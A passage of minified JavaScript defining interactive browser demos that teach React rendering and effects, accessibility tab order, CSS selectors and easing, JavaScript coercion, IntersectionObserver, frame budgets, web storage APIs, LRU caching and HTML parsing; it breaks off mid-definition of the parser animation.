  const T={id:'App',kids:[{id:'Header',kids:[]},{id:'Main',kids:[{id:'List',memo:false,kids:[{id:'Item 1',kids:[]},{id:'Item 2',kids:[]},{id:'Item 3',kids:[]}]},{id:'Sidebar',memo:false,kids:[]}]}]};
  const cnt={};let inline=false;const find=(n,id)=>n.id===id?n:n.kids.map(k=>find(k,id)).find(Boolean);
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn pri" data-u="App">setState in App</button><button class="btn pri" data-u="List">setState in List</button><button class="btn pri" data-u="Item 2">setState in Item 2</button><button class="btn" data-a="reset">Reset counts</button>';b.appendChild(c);
  const t=document.createElement('div');t.className='ctrls';t.innerHTML='<label class="toggle"><input type="checkbox" data-m="List"> memo(List)</label><label class="toggle"><input type="checkbox" data-m="Sidebar"> memo(Sidebar)</label><label class="toggle"><input type="checkbox" data-i="1"> Main passes style={{…}} to List</label>';b.appendChild(t);
  const tree=document.createElement('ul');tree.className='tree';b.appendChild(tree);const note=document.createElement('div');note.className='step-note';b.appendChild(note);
  const draw=hot=>{const li=n=>`<li><span class="node${hot&&hot.has(n.id)?' flash':''}" style="${hot&&hot.has(n.id)?'border-color:var(--c4)':''}">${n.memo?'memo(':''}${n.id}${n.memo?')':''} <span style="color:var(--mute);font-size:12px">· ${cnt[n.id]||0}</span></span>${n.kids.length?'<ul>'+n.kids.map(li).join('')+'</ul>':''}</li>`;tree.innerHTML=li(T);};
  const run=id=>{const hot=new Set();const walk=(n,root)=>{if(!root&&n.memo&&!(n.id==='List'&&inline))return;hot.add(n.id);cnt[n.id]=(cnt[n.id]||0)+1;n.kids.forEach(k=>walk(k,false));};walk(find(T,id),true);draw(hot);
    const skipped=['List','Sidebar'].filter(x=>find(T,x).memo&&!hot.has(x));
    note.textContent=`${hot.size} component${hot.size>1?'s':''} re-rendered.`+(id==='App'&&!skipped.length?' Every descendant re-renders by default, whether or not its props changed.':'')+(skipped.length?` ${skipped.join(' and ')} skipped thanks to memo, and so did ${skipped.length>1?'their':'its'} subtree.`:'')+(inline&&find(T,'List').memo&&hot.has('List')&&id!=='List'?' memo(List) was defeated: the inline style object is a new reference on every render.':'')+(id==='Item 2'?' State updates only re-render the owner and below; parents and siblings are untouched.':'');};
  c.onclick=e=>{const x=e.target.closest('button');if(!x)return;if(x.dataset.u)run(x.dataset.u);else{for(const k in cnt)delete cnt[k];draw();note.textContent='Counts reset.';}};
  t.onchange=e=>{if(e.target.dataset.m)find(T,e.target.dataset.m).memo=e.target.checked;else inline=e.target.checked;draw();};
  draw();note.textContent='Click a setState button.';
};

VIZ.effects=el=>{
  const b=hd(el,'Effect timing: the exact order','Parent renders Child. Both use useLayoutEffect and useEffect with cleanups. Pick a lifecycle event.');
  let strict=false;
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<label class="toggle"><input type="checkbox"> Strict Mode (development)</label>';b.appendChild(c);
  c.querySelector('input').onchange=e=>{strict=e.target.checked;show(cur)};
  const tag={render:['c1','render'],dom:['c4','commit'],paint:['c2','paint'],layout:['c3','layout'],effect:['c2','effect'],clean:['c4','cleanup']};
  const L={mount:[['render','Parent renders'],['render','Child renders'],['dom','DOM nodes inserted, refs attached'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['effect','Child useEffect'],['effect','Parent useEffect']],
    update:[['render','Parent renders (deps changed)'],['render','Child renders'],['dom','DOM mutations applied'],['clean','Child layout cleanup'],['clean','Parent layout cleanup'],['layout','Child useLayoutEffect'],['layout','Parent useLayoutEffect'],['paint','Browser paints'],['clean','Child effect cleanup'],['clean','Parent effect cleanup'],['effect','Child useEffect'],['effect','Parent useEffect']],
    unmount:[['clean','Parent layout cleanup'],['clean','Child layout cleanup'],['dom','DOM nodes removed'],['clean','Parent effect cleanup'],['clean','Child effect cleanup']]};
  const list=document.createElement('div');list.className='seq';const note=document.createElement('div');note.className='step-note';let cur='mount';
  const show=k=>{cur=k;let rows=L[k].slice();if(strict&&k==='mount')rows=rows.concat([['clean','Strict Mode: simulated unmount, all cleanups run'],['layout','Layout effects run again'],['effect','Effects run again']]);
    list.innerHTML=rows.map((r,i)=>`<div style="animation-delay:${i*40}ms"><b style="color:var(--${tag[r[0]][0]})">${tag[r[0]][1]}</b><span>${esc(r[1])}</span></div>`).join('');
    note.textContent=k==='mount'?(strict?'Strict Mode mounts, unmounts and remounts to prove your cleanups work. If a subscription doubles, a cleanup is missing.':'Children’s effects run before their parent’s: effects fire bottom-up, after the whole tree has committed.'):k==='update'?'Before re-running an effect, React runs the cleanup from the previous render, which saw the previous props and state.':'On unmount only cleanups run. Clear timers, abort fetches and remove listeners here.';};
  segs(b,'Event',[['mount','Mount'],['update','Update'],['unmount','Unmount']],'mount',show);
  b.appendChild(list);b.appendChild(note);show('mount');
};

VIZ.rsc=el=>{
  const b=hd(el,'Where you draw the ’use client’ boundary matters','A product page. Compare putting the directive at the page level vs only on the interactive leaves.');
  const T={page:[['layout.tsx','server'],['page.tsx','client'],['ProductInfo','client'],['Reviews','client'],['AddToCart','client'],['SearchBox','client']],leaf:[['layout.tsx','server'],['page.tsx','server'],['ProductInfo','server'],['Reviews','server'],['AddToCart','client'],['SearchBox','client']]};
  const JS={page:[100,'All six components plus their dependencies (date formatting, markdown renderer) ship and hydrate.'],leaf:[22,'Only the two interactive leaves ship JS. The rest arrives as rendered output in the RSC payload. Data is fetched on the server next to the components that need it.']};
  const out=document.createElement('div');
  const draw=k=>{out.innerHTML=`<div style="display:grid;grid-template-columns:repeat(auto-fit,minmax(150px,1fr));gap:8px;margin-bottom:12px">${T[k].map(x=>`<div class="chip${x[1]==='client'?' acc':''}"><b class="mono" style="font-size:13px">${x[0]}</b><small>${x[1]==='client'?'Client Component':'Server Component'}</small></div>`).join('')}</div><div class="lane"><span>Client JS</span><div class="track"><div class="seg" style="left:0;width:${JS[k][0]}%;background:var(--c3)"></div></div><span class="mono" style="width:44px;text-align:right">${JS[k][0]}%</span></div><div class="step-note">${esc(JS[k][1])} Relative sizes are illustrative.</div>`;};
  segs(b,'"use client" at',[['page','page.tsx'],['leaf','interactive leaves only']],'page',draw);
  b.appendChild(out);draw('page');
  const lg=document.createElement('div');lg.className='legend';lg.style.color='var(--mute)';lg.innerHTML='<span><i style="border-color:var(--line)"></i>Server: runs only on the server, zero JS</span><span><i style="border-color:var(--acc)"></i>Client: SSR + hydrated in the browser</span>';b.appendChild(lg);
};
VIZ.focusorder=el=>{
  const b=hd(el,'Tab order playground','Change each element’s tabindex, then press "Tab" to see where focus goes. A div is not focusable by default.');
  const E=[{n:'Logo link',f:true,t:'default'},{n:'Search input',f:true,t:'default'},{n:'div card',f:false,t:'default'},{n:'Menu button',f:true,t:'default'},{n:'Footer link',f:true,t:'default'}];
  const OPT=['default','0','-1','1','2'];let cur=-1;
  const grid=document.createElement('div');grid.style.cssText='display:grid;grid-template-columns:repeat(auto-fit,minmax(140px,1fr));gap:10px';
  const note=document.createElement('div');note.className='step-note';
  const order=()=>{const list=E.map((e,i)=>({i,ti:e.t==='default'?(e.f?0:null):+e.t})).filter(x=>x.ti!==null&&x.ti>=0);
    const pos=list.filter(x=>x.ti>0).sort((a,c)=>a.ti-c.ti||a.i-c.i),zero=list.filter(x=>x.ti===0);return pos.concat(zero).map(x=>x.i);};
  const draw=()=>{const o=order();
    grid.innerHTML=E.map((e,i)=>{const p=o.indexOf(i);return `<div style="border:2px solid ${o[cur]===i?'var(--acc)':'var(--line)'};border-radius:12px;padding:10px;background:${o[cur]===i?'color-mix(in srgb,var(--acc) 10%,var(--panel))':'var(--soft)'}"><div style="display:flex;justify-content:space-between;gap:6px"><b style="font-size:14px">${e.n}</b><span class="badge ${p<0?'bad':'acc'}">${p<0?'skipped':'#'+(p+1)}</span></div><label class="lbl" style="display:block;margin-top:8px">tabindex <select data-i="${i}" style="font:14px inherit;padding:4px;border-radius:6px;border:1px solid var(--line);background:var(--bg);color:var(--ink)">${OPT.map(x=>`<option${x===e.t?' selected':''}>${x}</option>`).join('')}</select></label></div>`}).join('');
    const pos=E.some(e=>+e.t>0);note.textContent=pos?'Positive tabindex values jump to the front of the order, ahead of everything else in the DOM. On a real page that means focus leaps around unpredictably. Avoid them.':E[2].t==='0'?'tabindex="0" makes the div focusable in DOM order. If it’s interactive, it also needs a role and keyboard handlers. Prefer a real button.':E.some(e=>e.t==='-1')?'tabindex="-1" elements are skipped by Tab but can still receive focus from el.focus().':'Natural order follows the DOM. Keep the DOM order matching the visual order.';};
  grid.onchange=e=>{const s=e.target.closest('select');if(!s)return;E[+s.dataset.i].t=s.value;cur=-1;draw();};
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<button class="btn pri" data-a="tab">Tab</button><button class="btn" data-a="stab">Shift + Tab</button><button class="btn" data-a="auto">Auto-play Tab</button><button class="btn" data-a="reset">Reset</button>';let at=null;
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const o=order();if(!o.length)return;if(a.dataset.a==='auto'){clearInterval(at);cur=-1;let k=0;at=setInterval(()=>{if(k>=o.length||!document.body.contains(c)){clearInterval(at);return;}cur=k++;draw();},800);return;}clearInterval(at);if(a.dataset.a==='tab')cur=(cur+1)%o.length;else if(a.dataset.a==='stab')cur=(cur-1+o.length)%o.length;else{E.forEach(x=>x.t='default');cur=-1;}draw();};
  b.appendChild(c);b.appendChild(grid);b.appendChild(note);draw();
};

VIZ.nthchild=el=>{
  const b=hd(el,':nth-child formula tester','The browser itself evaluates the selector against 12 items. Try An+B formulas.');
  b.innerHTML=`<div class="ctrls" style="flex-wrap:nowrap"><span class="mono" style="white-space:nowrap">li:<select id="nc-k" style="font:15px 'JetBrains Mono';padding:6px;border-radius:8px;border:1px solid var(--line);background:var(--bg);color:var(--ink)"><option>nth-child</option><option>nth-last-child</option><option>nth-of-type</option></select>(</span><input type="text" id="nc-f" value="2n+1" aria-label="Formula"><span class="mono">)</span></div><div class="ctrls"><span class="lbl">Presets</span>${['odd','even','3n','3n+1','-n+3','n+5','4'].map(p=>`<button class="btn" data-p="${p}">${p}</button>`).join('')}</div><ul id="nc-l" style="list-style:none;padding:0;margin:0;display:grid;grid-template-columns:repeat(6,minmax(0,1fr));gap:8px"></ul><div class="step-note" id="nc-n"></div>`;
  const ul=b.querySelector('#nc-l');ul.innerHTML=Array.from({length:12},(x,i)=>`<li style="border:1px solid var(--line);border-radius:10px;padding:12px 0;text-align:center;font:600 15px 'JetBrains Mono';transition:background .2s">${i+1}</li>`).join('');
  const run=()=>{const f=b.querySelector('#nc-f').value.trim(),k=b.querySelector('#nc-k').value;let hits=[],err=false;
    [...ul.children].forEach((li,i)=>{let m=false;try{m=li.matches(':'+k+'('+f+')')}catch(e){err=true}if(m)hits.push(i+1);li.style.background=m?'var(--c2)':'var(--soft)';li.style.color=m?'#fff':'var(--ink)';});
    b.querySelector('#nc-n').textContent=err?'That isn’t a valid An+B expression.':`Matches ${hits.length?hits.join(', '):'nothing'}. `+(/^-n/.test(f)?'-n+B selects the first B items.':/^n\+/.test(f)?'n+B selects item B onward.':k==='nth-last-child'?'Counting starts from the end.':'n counts 0, 1, 2…, and A·n+B must be a positive position.');};
  b.oninput=run;b.onchange=run;b.onclick=e=>{const t=e.target.closest('[data-p]');if(t){b.querySelector('#nc-f').value=t.dataset.p;run();}};run();
};

VIZ.easing=el=>{
  const b=hd(el,'Easing curves side by side','Press Play. Every ball takes the same time; only the timing function differs.');
  const E=[['linear','linear'],['ease','ease'],['ease-in','ease-in'],['ease-out','ease-out'],['ease-in-out','ease-in-out'],['overshoot','cubic-bezier(.34,1.56,.64,1)']];
  let dur=800,on=false;
  const c=document.createElement('div');c.className='ctrls';c.innerHTML=`<button class="btn pri" id="ea-p">Play</button><label class="lbl" style="flex:1;min-width:200px">Duration <b id="ea-d">800ms</b><input type="range" min="150" max="2000" step="50" value="800"></label>`;b.appendChild(c);
  const tr=document.createElement('div');b.appendChild(tr);
  tr.innerHTML=E.map(e=>`<div class="lane"><span class="mono" style="font-size:12.5px">${e[0]}</span><div class="track" style="height:30px;overflow:visible"><div class="ball" style="position:absolute;top:3px;left:0;width:24px;height:24px;border-radius:50%;background:${e[0]==='ease-out'?'var(--acc)':'var(--c1)'};transition-property:transform;transition-timing-function:${e[1]}"></div></div></div>`).join('');
  const play=()=>{on=!on;tr.querySelectorAll('.track').forEach(t=>{const d=t.clientWidth-24;const ball=t.firstElementChild;ball.style.transitionDuration=dur+'ms';ball.style.transform=on?`translateX(${d}px)`:'translateX(0)';});};
  c.querySelector('#ea-p').onclick=play;
  c.querySelector('input').oninput=e=>{dur=+e.target.value;c.querySelector('#ea-d').textContent=dur+'ms';};
  const n=document.createElement('div');n.className='step-note';n.textContent='Watch the ends: ease-out arrives gently, which is why it suits elements entering. ease-in feels sluggish at the start and abrupt at the end, so keep it for exits. The overshoot curve gives a springy feel.';b.appendChild(n);
};

VIZ.coercion=el=>{
  const b=hd(el,'Equality and coercion lab','Pick two values. The results are computed by your browser’s JavaScript engine.');
  const V=[['0',()=>0],['"0"',()=>'0'],['""',()=>''],['"1"',()=>'1'],['1',()=>1],['true',()=>true],['false',()=>false],['null',()=>null],['undefined',()=>undefined],['NaN',()=>NaN],['[]',()=>[]],['[0]',()=>[0]],['{}',()=>({})],['" "',()=>' ']];
  let A='[]',B='false';
  const pick=(lbl,cur,on)=>{const d=document.createElement('div');d.className='ctrls';d.innerHTML=`<span class="lbl" style="width:22px">${lbl}</span>`+V.map(v=>`<button class="btn mono" style="min-width:52px;font-size:13.5px" data-v='${esc(v[0])}' aria-pressed="${v[0]===cur}">${esc(v[0])}</button>`).join('');d.onclick=e=>{const t=e.target.closest('button');if(!t)return;d.querySelectorAll('button').forEach(x=>x.setAttribute('aria-pressed',x===t));on(t.dataset.v);};return d;};
  b.appendChild(pick('a',A,v=>{A=v;draw()}));b.appendChild(pick('b',B,v=>{B=v;draw()}));
  const out=document.createElement('div');b.appendChild(out);
  const ty=x=>x===null?'null':Array.isArray(x)?'array':typeof x;
  const prim=x=>{if(x===null||typeof x!=='object')return x;return String(x);};
  const explain=(a,c)=>{const ta=ty(a),tc=ty(c);const s=[];
    if(ta===tc||(typeof a===typeof c&&a!==null&&c!==null))s.push('Same type, so == behaves like ===. Objects compare by reference.');
    else if((a==null)&&(c==null))s.push('null and undefined are loosely equal to each other, and to nothing else.');
    else if(a==null||c==null)s.push('null and undefined are only == to each other. No conversion happens.');
    else{let x=a,y=c;
      if(typeof x==='boolean'){s.push(`Boolean ${x} → number ${+x}`);x=+x;}
      if(typeof y==='boolean'){s.push(`Boolean ${y} → number ${+y}`);y=+y;}
      if(typeof x==='object'){const p=prim(x);s.push(`Object ${JSON.stringify(x)} → primitive "${p}" (via toString)`);x=p;}
      if(typeof y==='object'){const p=prim(y);s.push(`Object ${JSON.stringify(y)} → primitive "${p}" (via toString)`);y=p;}
      if(typeof x==='string'&&typeof y==='number'){s.push(`String "${x}" → number ${Number(x)}`);x=Number(x);}
      if(typeof y==='string'&&typeof x==='number'){s.push(`String "${y}" → number ${Number(y)}`);y=Number(y);}
      s.push(`Compare ${typeof x==='string'?'"'+x+'"':String(x)} with ${typeof y==='string'?'"'+y+'"':String(y)}`);}
    return s;};
  const show=v=>{try{return typeof v==='string'?'"'+v+'"':Array.isArray(v)?JSON.stringify(v):typeof v==='object'&&v?JSON.stringify(v):String(v)}catch(e){return String(v)}};
  const draw=()=>{const a=V.find(v=>v[0]===A)[1](),c=V.find(v=>v[0]===B)[1]();const Y=x=>`<b style="color:${x?'var(--ok)':'var(--bad)'}">${x}</b>`;let plus;try{plus=a+c}catch(e){plus='TypeError'}
    out.innerHTML=`<div class="metric"><div><span>a == b</span>${Y(a==c)}</div><div><span>a === b</span>${Y(a===c)}</div><div><span>Object.is(a, b)</span>${Y(Object.is(a,c))}</div><div><span>a + b</span><b class="mono" style="font-size:16px">${esc(show(plus))}</b></div><div><span>Boolean(a), Boolean(b)</span><b class="mono" style="font-size:16px">${!!a}, ${!!c}</b></div></div><div class="seq">${explain(a,c).map((x,i)=>`<div><b>== step ${i+1}</b><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div>`;};
  draw();
};

VIZ.io=el=>{
  const b=hd(el,'IntersectionObserver, live','Scroll inside the box. A real observer reports how much of the pink target is visible.');
  let rm='0px';
  segs(b,'rootMargin',[['0px','0px'],['100px','100px (load early)'],['-40px','-40px (well inside)']],rm,v=>{rm=v;setup();});
  const wrap=document.createElement('div');wrap.style.cssText='display:grid;grid-template-columns:minmax(0,1.3fr) minmax(0,1fr);gap:14px;align-items:start';
  wrap.innerHTML=`<div id="io-root" style="height:240px;overflow-y:auto;border:1px solid var(--line);border-radius:12px;background:var(--soft);padding:12px"><p class="lbl">Scroll down ↓</p><div style="height:320px"></div><div id="io-t" style="height:110px;border-radius:10px;background:var(--c3);color:#fff;display:grid;place-items:center;font:600 14px 'JetBrains Mono'">target</div><div style="height:320px"></div></div><div><div class="metric" style="grid-template-columns:1fr"><div><span>isIntersecting</span><b id="io-i">false</b></div><div><span>intersectionRatio</span><b id="io-r">0.00</b></div></div><div class="track" style="height:14px"><div id="io-b" class="seg" style="left:0;width:0;background:var(--c2)"></div></div><div class="seq" id="io-log" style="max-height:120px;overflow:auto"></div></div>`;
  b.appendChild(wrap);
  const mq=window.matchMedia('(max-width:600px)');const lay=()=>{wrap.style.gridTemplateColumns=mq.matches?'minmax(0,1fr)':'minmax(0,1.3fr) minmax(0,1fr)'};lay();
  let obs;const root=wrap.querySelector('#io-root'),t=wrap.querySelector('#io-t'),log=wrap.querySelector('#io-log');
  const setup=()=>{if(obs)obs.disconnect();log.innerHTML='';
    obs=new IntersectionObserver(es=>{es.forEach(e=>{wrap.querySelector('#io-i').textContent=e.isIntersecting;wrap.querySelector('#io-i').style.color=e.isIntersecting?'var(--ok)':'var(--ink)';wrap.querySelector('#io-r').textContent=e.intersectionRatio.toFixed(2);wrap.querySelector('#io-b').style.width=(e.intersectionRatio*100)+'%';
      log.insertAdjacentHTML('afterbegin',`<div><b>callback</b><span class="mono" style="font-size:12.5px">ratio ${e.intersectionRatio.toFixed(2)}</span></div>`);while(log.children.length>6)log.lastChild.remove();});},{root,rootMargin:rm,threshold:[0,.25,.5,.75,1]});obs.observe(t);};
  setup();
  const n=document.createElement('div');n.className='step-note';n.textContent='The callback only fires when a threshold (0, 0.25, 0.5, 0.75, 1) is crossed, not on every scroll pixel. A positive rootMargin triggers before the target is visible, which is ideal for preloading images or the next page of an infinite list.';b.appendChild(n);
};

VIZ.frame=el=>{
  const b=hd(el,'The frame budget','Drag the JavaScript work per frame. Each bar is one frame; the dashed line is the deadline.');
  let js=6,hz=60;
  segs(b,'Display',[['60','60 Hz (16.7 ms)'],['120','120 Hz (8.3 ms)']],'60',v=>{hz=+v;draw()});
  const s=document.createElement('label');s.className='lbl';s.innerHTML='JS per frame: <b id="fr-j">6 ms</b><input type="range" min="0" max="40" step="1" value="6">';b.appendChild(s);
  s.querySelector('input').oninput=e=>{js=+e.target.value;draw()};
  const out=document.createElement('div');b.appendChild(out);
  const draw=()=>{b.querySelector('#fr-j').textContent=js+' ms';const budget=1000/hz,style=2.5,lay=3,paint=2,total=js+style+lay+paint;const scale=Math.max(45,total+5);
    const frames=Math.ceil(total/budget),fps=Math.min(hz,Math.round(1000/(frames*budget)));
    out.innerHTML=`<div style="position:relative;margin:14px 0 6px">${[0,1,2,3].map(i=>{const jitter=[0,1.5,-1,0.5][i];const j=Math.max(0,js+jitter),tt=j+style+lay+paint;return `<div class="lane"><span>Frame ${i+1}</span><div class="track" style="height:24px;background:var(--soft)"><div class="seg" style="left:0;width:${j/scale*100}%;background:var(--c3)"></div><div class="seg" style="left:${j/scale*100}%;width:${style/scale*100}%;background:var(--c1)"></div><div class="seg" style="left:${(j+style)/scale*100}%;width:${lay/scale*100}%;background:var(--c4)"></div><div class="seg" style="left:${(j+style+lay)/scale*100}%;width:${paint/scale*100}%;background:var(--c2)"></div><div class="mark" style="left:${budget/scale*100}%"></div></div><span class="mono" style="width:58px;text-align:right;font-size:12.5px;color:${tt>budget?'var(--bad)':'var(--ok)'}">${tt.toFixed(1)}ms</span></div>`}).join('')}</div>
    <div class="legend" style="color:var(--mute)"><span><i style="border-color:var(--c3)"></i>JS</span><span><i style="border-color:var(--c1)"></i>Style</span><span><i style="border-color:var(--c4)"></i>Layout</span><span><i style="border-color:var(--c2)"></i>Paint + composite</span></div>
    <div class="metric"><div><span>Work per frame</span><b>${total.toFixed(1)} ms</b></div><div><span>Budget</span><b>${budget.toFixed(1)} ms</b></div><div><span>Effective frame rate</span><b style="color:${fps<hz?'var(--bad)':'var(--ok)'}">~${fps} fps</b></div></div><div class="step-note">${total<=budget?'Within budget: smooth.':js>=50?'Over 50 ms of JS is a long task: input waits, and INP suffers.':'Over budget: the browser misses the deadline, so this frame is shown late and the animation stutters. Break up the work, yield, or move it to a worker.'}</div>`;};
  draw();
};

VIZ.livestore=el=>{
  const b=hd(el,'Live storage console','Each button calls the real API in this page. Errors are shown, not hidden.');
  const log=document.createElement('div');log.className='seq';
  const w=(k,m,bad)=>{log.insertAdjacentHTML('afterbegin',`<div><b style="color:${bad?'var(--bad)':'var(--acc2)'}">${esc(k)}</b><span class="mono" style="font-size:13px;overflow-wrap:anywhere">${esc(m)}</span></div>`);while(log.children.length>8)log.lastChild.remove();};
  const A={
    ls:()=>{const n=(+localStorage.getItem('demo-visits')||0)+1;localStorage.setItem('demo-visits',String(n));w('localStorage',`demo-visits = "${n}" (a string, survives reloads)`);},
    ss:()=>{const n=(+sessionStorage.getItem('demo-tab')||0)+1;sessionStorage.setItem('demo-tab',String(n));w('sessionStorage',`demo-tab = "${n}" (this tab only)`);},
    ck:()=>{document.cookie='demo=hello-'+Date.now()%1000+'; Max-Age=3600; SameSite=Lax; Path=/';w('document.cookie',document.cookie||'(empty: cookies blocked here, or none readable by JS)');},
    big:()=>{try{localStorage.setItem('demo-big','x'.repeat(6*1024*1024));w('quota','6 MB stored?! This browser has a large quota.');}catch(e){w('quota',e.name+': '+e.message.slice(0,80),true);}finally{try{localStorage.removeItem('demo-big')}catch(e){}}},
    idb:()=>{const r=indexedDB.open('demo-db',1);r.onupgradeneeded=()=>r.result.createObjectStore('notes',{autoIncrement:true});r.onerror=()=>w('IndexedDB',String(r.error),true);
      r.onsuccess=()=>{const db=r.result,tx=db.transaction('notes','readwrite'),st=tx.objectStore('notes');st.add({text:'note',at:new Date(),tags:['a','b']});const c=st.count();c.onsuccess=()=>w('IndexedDB',`stored a structured object (Date, array kept). Records: ${c.result}`);tx.oncomplete=()=>db.close();};},
    est:async()=>{if(!navigator.storage||!navigator.storage.estimate)return w('estimate','navigator.storage.estimate() not available',true);const e=await navigator.storage.estimate();w('estimate',`usage ${(e.usage/1024).toFixed(1)} KB of quota ${(e.quota/1024/1024).toFixed(0)} MB`);},
    clr:()=>{['demo-visits'].forEach(k=>localStorage.removeItem(k));sessionStorage.removeItem('demo-tab');document.cookie='demo=; Max-Age=0; Path=/';try{indexedDB.deleteDatabase('demo-db')}catch(e){}w('cleared','Demo keys removed from every store');}
  };
  const c=document.createElement('div');c.className='ctrls';
  c.innerHTML=[['ls','localStorage +1'],['ss','sessionStorage +1'],['ck','Set a cookie'],['idb','IndexedDB add'],['big','Try to store 6 MB'],['est','Storage estimate'],['clr','Clear demo data']].map(x=>`<button class="btn" data-a="${x[0]}">${x[1]}</button>`).join('');
  c.onclick=async e=>{const t=e.target.closest('button');if(!t)return;try{await A[t.dataset.a]();}catch(err){w(t.textContent,(err.name||'Error')+': '+String(err.message||err).slice(0,90),true);}};
  b.appendChild(c);b.appendChild(log);
};

VIZ.lru=el=>{
  const b=hd(el,'LRU cache simulator','Request keys. Hits move the key to the most-recent end; misses insert it and evict the least recently used when full.');
  let cap=3,m=new Map(),hit=0,miss=0;const log=document.createElement('div');log.className='seq';
  const c=document.createElement('div');c.className='ctrls';c.innerHTML='<span class="lbl">Request</span>'+['A','B','C','D','E'].map(k=>`<button class="btn mono" data-k="${k}" style="min-width:48px">${k}</button>`).join('')+'<button class="btn" data-a="reset">Reset</button>';
  const s=document.createElement('label');s.className='lbl';s.innerHTML='Capacity: <b id="lru-c">3</b><input type="range" min="2" max="5" value="3">';
  const row=document.createElement('div');const met=document.createElement('div');met.className='metric';
  const draw=(hl,ev)=>{b.querySelector('#lru-c').textContent=cap;const keys=[...m.keys()];
    row.innerHTML=`<div style="display:flex;align-items:center;gap:8px;flex-wrap:wrap;margin:10px 0"><span class="lbl">least recent</span>${Array.from({length:cap},(x,i)=>{const k=keys[i];return `<div class="chip mono${k===hl?' ok':''}" style="min-width:56px;text-align:center;font-size:16px;${k?'':'opacity:.4'}">${k||'·'}</div>`}).join('<span class="arw">→</span>')}<span class="lbl">most recent</span>${ev?`<span class="badge bad">evicted ${ev}</span>`:''}</div>`;
    met.innerHTML=`<div><span>Hits</span><b style="color:var(--ok)">${hit}</b></div><div><span>Misses</span><b style="color:var(--bad)">${miss}</b></div><div><span>Hit ratio</span><b>${hit+miss?Math.round(hit/(hit+miss)*100):0}%</b></div>`;};
  c.onclick=e=>{const t=e.target.closest('button');if(!t)return;if(t.dataset.a){m=new Map();hit=miss=0;log.innerHTML='';draw();return;}
    const k=t.dataset.k;let ev=null;if(m.has(k)){hit++;const v=m.get(k);m.delete(k);m.set(k,v);log.insertAdjacentHTML('afterbegin',`<div><b style="color:var(--ok)">get(${k})</b><span>hit, moved to most recent</span></div>`);}
    else{miss++;m.set(k,1);if(m.size>cap){ev=m.keys().next().value;m.delete(ev);}log.insertAdjacentHTML('afterbegin',`<div><b style="color:var(--bad)">get(${k})</b><span>miss, fetched and inserted${ev?'; evicted '+ev+' (least recently used)':''}</span></div>`);}
    while(log.children.length>6)log.lastChild.remove();draw(k,ev);};
  s.querySelector('input').oninput=e=>{cap=+e.target.value;while(m.size>cap)m.delete(m.keys().next().value);draw();};
  b.appendChild(c);b.appendChild(s);b.appendChild(row);b.appendChild(met);b.appendChild(log);draw();
};

VIZ.batching=el=>{
  const b=hd(el,'Batching and updater functions','Each button runs a click handler that calls the setter three times. Compare the final count and how many renders happen.');
  let count=0,renders=1,legacy=false;
  const t=document.createElement('div');t.className='ctrls';t.innerHTML='<label class="toggle"><input type="checkbox"> Simulate React 17 (no batching outside events)</label>';t.querySelector('input').onchange=e=>{legacy=e.target.checked;};b.appendChild(t);
  const c=document.createElement('div');c.className='ctrls';
  c.innerHTML='<button class="btn" data-a="v">setCount(count + 1) ×3</button><button class="btn" data-a="f">setCount(c =&gt; c + 1) ×3</button><button class="btn" data-a="t">×3 inside setTimeout</button><button class="btn" data-a="r">Reset</button>';b.appendChild(c);
  const out=document.createElement('div');b.appendChild(out);
  const draw=(q,n)=>{out.innerHTML=`<div class="metric"><div><span>count</span><b style="font-size:28px;color:var(--acc)">${count}</b></div><div><span>Total renders</span><b style="font-size:28px">${renders}</b></div></div>${q?`<div class="seq">${q.map((x,i)=>`<div><b>update ${i+1}</b><span class="mono" style="font-size:13px">${esc(x)}</span></div>`).join('')}</div>`:''}${n?`<div class="step-note">${esc(n)}</div>`:''}`;};
  c.onclick=e=>{const a=e.target.closest('button');if(!a)return;const k=a.dataset.a,s=count;
    if(k==='r'){count=0;renders=1;draw(null,'Reset.');return;}
    if(k==='v'){count=s+1;renders++;draw([`setCount(${s} + 1) → queue "replace with ${s+1}"`,`setCount(${s} + 1) → queue "replace with ${s+1}"`,`setCount(${s} + 1) → queue "replace with ${s+1}"`],`All three read count = ${s} from this render’s snapshot, so the result is ${s+1}, not ${s+3}. One batched render.`);}
    else if(k==='f'){count=s+3;renders++;draw([`c => c + 1 → ${s} becomes ${s+1}`,`c => c + 1 → ${s+1} becomes ${s+2}`,`c => c + 1 → ${s+2} becomes ${s+3}`],'Updater functions are queued and applied in order to the latest value. One batched render, correct result.');}
    else{if(legacy){count=s+1;renders+=3;draw([`render with ${s+1}`,`render with ${s+1}`,`render with ${s+1}`],'React 17 outside an event handler: each setter rendered synchronously, so 3 renders. The closure still held the old count, so the value is only +1.');}
      else{count=s+1;renders++;draw([`queue "replace with ${s+1}"`,`queue "replace with ${s+1}"`,`queue "replace with ${s+1}"`],'React 18+ batches automatically everywhere, including timeouts, promises and native handlers. One render. Use c => c + 1 if you want +3.');}}
  };
  draw(null,'Start with count = 0 and 1 render (the mount).');
};
const nodeW=t=>Math.max(44,t.length*7.4+18);
VIZ.parseanim=el=>{
  const b=hd(el,'Animated: the parser builds a tree','Press Play, or scrub. Watch characters get consumed, tokens get emitted, the stack of open elements grow and shrink, and nodes attach to the tree. Amber nodes are created by the parser itself.');
  const src='<body><h1>Hi</h1><p>Text</p></body>';
  const N=(id,p,l,ty)=>({id,p,l,ty});
  const base=[N('doc',null,'#document','doc')];
  const n1=base.concat([N('html','doc','html','imp'),N('head','html','head','imp'),N('body','html','body','el')]);
  const n2=n1.concat([N('h1','body','h1','el')]),n3=n2.concat([N('t1','h1','"Hi"','txt')]),n5=n3.concat([N('p','body','p','el')]),n6=n5.concat([N('t2','p','"Text"','txt')]);
  const S=[
    {a:0,z:0,tok:'waiting for bytes',st:[],nd:base,cap:'The response starts streaming. The parser has an empty <b>#document</b> and its tokenizer is in the <b>data state</b>.'},
    {a:0,z:6,tok:'StartTag: body',st:['html','body'],nd:n1,cap:'The tokenizer emits <b>StartTag body</b>. No html or head was written, so the tree builder <b>creates them itself</b> (amber) before inserting body. Your source never contains these elements, but your DOM always does.',t:3200},
    {a:6,z:10,tok:'StartTag: h1',st:['html','body','h1'],nd:n2,cap:'<b>StartTag h1</b> creates an element, appends it to the current node (body) and pushes it onto the <b>stack of open elements</b>.'},
